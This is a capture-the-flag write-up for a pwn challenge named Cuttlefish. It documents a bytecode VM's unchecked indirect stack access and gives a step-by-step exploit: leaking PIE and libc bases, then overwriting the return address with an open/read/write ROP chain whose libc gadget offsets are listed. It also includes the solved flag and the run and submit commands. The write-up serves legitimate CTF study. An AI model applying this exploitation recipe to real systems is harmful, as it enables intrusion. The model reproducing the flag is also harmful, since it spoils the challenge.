# Challenge 94 — Cuttlefish (Pwn, 100)

**Status: SOLVED and VERIFIED via CTFd (`status: correct`).**
**Flag:** `BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}`

## Files
- Handout: `/home/thinh/ctf/bypassctf/artifacts/94/cuttlefish-handout.tar.gz`
  (cuttlefish, libc.so.6 / ld-linux-x86-64.so.2 — Ubuntu GLIBC 2.35-0ubuntu3.19, README.txt)
- Extracted (untouched): `/home/thinh/ctf/bypassctf/scratch/94/extract/`
- Disassembly: `/home/thinh/ctf/bypassctf/scratch/94/cuttlefish.dis`
- Exploit: `/home/thinh/ctf/bypassctf/scratch/94/exploit_cuttlefish.py`
- No-op libseccomp stub used for local testing with the shipped glibc:
  `/home/thinh/ctf/bypassctf/scratch/stub/libseccomp.so.2` (source `seccomp_stub.c`)

Remote: `nc 20.207.193.56 9103`. Local: `./ld-linux-x86-64.so.2 --library-path . ./cuttlefish`
(host libseccomp needs glibc 2.43, so under the shipped 2.35 loader put the stub first in `--library-path`).

## Binary
- x86-64 PIE, Full RELRO, NX, canary, stripped; imports libseccomp and:
  read, write, malloc, puts, setvbuf, alarm, __stack_chk_fail. **No open import** (ROP must reach libc).
- `main` (0x14c3): alarm(60); install seccomp allowlist (read, write, open, openat, close, fstat,
  lseek, newfstatat, mmap, munmap, brk, exit, exit_group, rt_sigreturn — default KILL, no execve);
  read 4-byte LE length; require 1 <= len <= 0x800; malloc(0x800); read_full(program);
  puts("ink loaded. running."); `vm(prog,len)`; puts("done.").

## VM protocol / ISA (`vm` at 0x1250)
Straight-line bytecode; **no control flow**. Frame (after `sub rsp,0x158`):
- `regs[8]` at rsp+0x00..0x3f
- `mem[32]` at rsp+0x40..0x13f (normal indexed access masks index to 5 bits)
- stack canary at rsp+0x148 (slot 33)
- saved rbx/rbp/r12/r13 at rsp+0x158..0x170 (slots 35..38)
- return into main at rsp+0x178 (slot 39) = PIE+0x1761
- main frame: main_rsp = vm_rsp+0x180; main canary slot 41; saved rbp slot 44;
  main's return into `__libc_start_call_main` at slot 45 = libc+0x29d90

Opcodes (step is variable length, counter `rbx`):
| op | mnemonic | length | semantics |
|----|----------|--------|-----------|
| 0x10 | MOVI  | 10 | reg[byte1&7] = imm64 (LE at +2) |
| 0x11 | MOV   | 3  | reg[dst] = reg[src] |
| 0x12 | ADD   | 3  | reg[dst] += reg[src] |
| 0x13 | SUB   | 3  | reg[dst] -= reg[src] |
| 0x14 | XOR   | 3  | reg[dst] ^= reg[src] |
| 0x20 | LOAD  | 3  | reg[dst] = mem[byte2 & 0x1f] |
| 0x21 | STORE | 3  | mem[byte1 & 0x1f] = reg[src] |
| 0x30 | LOAD_IND  | 3 | reg[dst] = *(u64*)(rsp + 0x40 + reg[byte2]*8)  **index not masked/bounds-checked** |
| 0x31 | STORE_IND | 3 | *(u64*)(rsp + 0x40 + reg[byte1]*8) = reg[byte2] **unchecked** |
| 0x40 | WRITE | 2  | write(1, &reg[byte1&7], 8) |
| 0x41 | READ  | 2  | read_full(0, &reg[byte1&7], 8) (8 bytes) |
| other | halt | - | jump to epilogue (canary check, unwind, ret) |

## Root cause
The indirect access at 0x30/0x31 computes the address from the full 64-bit register value:
`rsp + 0x40 + reg*8` — no mask to the 32 mem slots. This gives arbitrary 8-byte
stack read/write relative to the VM frame, including saved return addresses.

## Exploit
1. Leak from stack via `LOAD_IND`:
   - slot 39 (`movi r7,39; load_ind r5,r7`) = PIE+0x1761 → PIE base (sub 0x1761).
   - slot 45 = libc+0x29d90 → libc base (sub 0x29d90).
2. Build a ROP chain using libc 2.35 offsets and write it with `STORE_IND` to slots 39..:
   `movi r5, off; add r5, libc_base` (or `add r5, pie_base`) then
   `movi r4, slot; store_ind r4, r5`.  (regs r2=PIE base, r3=libc base, r4/r5 scratch)
3. `WRITE r0` an 8-byte marker (0x1122334455667788), then an invalid opcode → halt →
   epilogue checks the untouched canary and returns into chain.
4. Chain (use PIE+0x4100.. as scratch: section .bss ends at 0x4030 and the last
   LOAD segment memsz ends at 0x4030, but the whole 0x4000-0x5000 page is mapped RW at
   page granularity; empirically the bytes after 0x4030 held stale non-zero file data, so
   write/replace what you use):
   - `read(0, PIE+0x4100, 0x40)` — exploit sends `"/flag.txt\0"` after seeing the marker
   - `open(PIE+0x4100, 0, 0)`
   - `xchg eax, edi; ret` (libc+0x164e3e) to move fd into rdi
   - `read(fd, PIE+0x4200, 0x100)`
   - `write(1, PIE+0x4200, 0x100)`
   - `exit(0)`
5. Stack alignment: `ret_slot` is 8 mod 16; the builder inserts a bare `ret` gadget before
   a call block whenever the function's chain index is even (function entry needs rsp≡8 mod 16).

### Libc offsets (Ubuntu GLIBC 2.35-0ubuntu3.19, shipped libc.so.6)
- `pop rdi; ret` 0x2a3e5
- `pop rsi; ret` 0x2be51
- `pop rdx; pop rbx; ret` 0x90399  (there is **no** `pop rdx; ret` in this libc)
- `xchg eax, edi; ret` 0x164e3e
- `ret` 0x29cd6
- open 0x114470, read 0x114760, write 0x114800, exit 0x45580, environ 0x222200
- `__libc_start_call_main` return after `call main`: 0x29d90
- PIE offsets: vm return 0x1761, vm frame bits as above.

## Commands
```
cd /home/thinh/ctf/bypassctf/scratch/94
python3 -I exploit_cuttlefish.py local      # uses shipped loader+libc + no-op libseccomp
python3 -I exploit_cuttlefish.py remote 20.207.193.56 9103
python3 -I /home/thinh/ctf/bypassctf/scratch/submit_flag.py 94 'BYPASS_CTF{...}'
```

## Verification
`submit_flag.py 94 'BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}'`
→ `{"success": true, "data": {"status": "correct", "message": "Correct"}}`

## What failed / gotchas
- Running the shipped libc against the host's `/lib64/libseccomp.so.2` fails with
  `GLIBC_ABI_DT_RELR not found` (host needs glibc 2.43). Fixed with a no-op libseccomp stub
  loaded first via `--library-path ../stub:extract` for local testing only.
- First local run appeared to fail because `/flag.txt` does not exist locally; re-tested with
  `/etc/hostname` via the same ROP read into PATH and it printed the hostname.
- PIE+0x4100 is readable/writable but is not zero (file-backed tail / BSS page); harmless
  for a scratch buffer, just don't assume zeros.
